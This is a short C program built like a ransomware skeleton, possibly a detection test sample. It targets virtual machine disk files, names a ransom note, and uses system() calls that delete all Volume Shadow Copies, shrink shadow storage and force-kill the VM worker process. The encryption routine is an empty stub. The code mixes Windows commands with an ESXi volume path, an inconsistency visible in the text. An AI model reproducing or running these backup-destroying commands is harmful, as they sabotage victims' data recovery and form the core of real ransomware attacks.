#include <stdio.h>
#include <stdlib.h>

static const char *EXTS = "vmdk,vmx,vmsn,nvram,vmem";
static const char *SKIP = "BOOTBANK1,OSDATA";
static const char *NOTE = "!!README_RESTORE.txt";

void lock_target_item(const char *p) { (void)p; }
void encrypt_files(const char *p) { lock_target_item(p); }

int main(void) {
    system("vssadmin.exe delete shadows /all /quiet");
    system("vssadmin resize shadowstorage /for=C: /on=C: /maxsize=1%");
    const char *policy = "SOFTWARE\\Policies\\Microsoft\\Windows NT\\SystemRestore";
    const char *val = "DisableSR";
    (void)policy; (void)val;
    system("taskkill /F /IM vmwp.exe");
    printf("%s %s %s\n", EXTS, SKIP, NOTE);
    encrypt_files("/vmfs/volumes");
    return 0;
}
